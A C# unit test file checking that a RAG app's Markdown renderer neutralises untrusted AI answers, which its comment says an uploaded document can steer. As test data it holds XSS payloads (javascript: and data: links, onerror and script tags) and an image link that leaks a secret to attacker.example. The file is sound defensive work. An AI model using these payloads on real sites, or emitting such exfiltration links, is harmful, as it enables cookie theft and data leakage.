using RagPoc.Web.Services;

namespace RagPoc.Tests.Web;

/// <summary>AI answers are untrusted (an uploaded document can steer the model), so rendering must not produce active content.</summary>
public class MarkdownRendererTests
{
    private readonly MarkdownRenderer _renderer = new();

    private string Render(string markdown) => _renderer.Render(markdown).Value;

    [Theory]
    [InlineData("[click](javascript:alert(document.cookie))")]
    [InlineData("[click](JaVaScRiPt:alert(1))")]
    [InlineData("[click](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)")]
    [InlineData("[click](vbscript:msgbox(1))")]
    public void Script_links_lose_their_url(string markdown)
    {
        var html = Render(markdown);

        Assert.DoesNotContain("javascript:", html, StringComparison.OrdinalIgnoreCase);
        Assert.DoesNotContain("data:", html, StringComparison.OrdinalIgnoreCase);
        Assert.DoesNotContain("vbscript:", html, StringComparison.OrdinalIgnoreCase);
        Assert.Contains("click", html, StringComparison.Ordinal);
    }

    [Fact]
    public void Images_are_dropped_so_nothing_loads_automatically()
    {
        var html = Render("Answer ![](https://attacker.example/x?d=secret) done");

        Assert.DoesNotContain("<img", html, StringComparison.OrdinalIgnoreCase);
        Assert.DoesNotContain("attacker.example", html, StringComparison.Ordinal);
    }

    [Fact]
    public void Generic_attributes_and_raw_html_cannot_add_event_handlers()
    {
        var html = Render("Click me{onclick=\"alert(1)\"}\n\n<img src=x onerror=alert(1)>\n\n<script>alert(1)</script>");

        // The markup may still appear as visible (escaped) text; what matters is that no element carries it.
        var document = new AngleSharp.Html.Parser.HtmlParser().ParseDocument(html);
        var elements = document.Body!.QuerySelectorAll("*");
        Assert.DoesNotContain(elements, e => e.Attributes.Any(a => a.Name.StartsWith("on", StringComparison.OrdinalIgnoreCase)));
        Assert.DoesNotContain(elements, e => e.LocalName is "script" or "img");
    }

    [Fact]
    public void Web_and_mail_links_survive_and_open_safely()
    {
        var html = Render("See [the policy](https://example.com/policy) or [mail us](mailto:hr@example.com).");

        Assert.Contains("href=\"https://example.com/policy\"", html, StringComparison.Ordinal);
        Assert.Contains("href=\"mailto:hr@example.com\"", html, StringComparison.Ordinal);
        Assert.Contains("rel=\"noopener noreferrer nofollow\"", html, StringComparison.Ordinal);
    }

    [Fact]
    public void Citations_become_badges_in_text_but_not_in_code_or_links()
    {
        var html = Render("You get 24 days [1][2].\n\nUse `items[1]` here, see [docs [3]](https://example.com).\n\n```\narray[4]\n```");

        Assert.Contains("24 days <sup class=\"cite\">1</sup><sup class=\"cite\">2</sup>.", html, StringComparison.Ordinal);
        Assert.Contains("<code>items[1]</code>", html, StringComparison.Ordinal);
        Assert.Contains("docs [3]</a>", html, StringComparison.Ordinal);
        Assert.Contains("array[4]", html, StringComparison.Ordinal);
    }
}
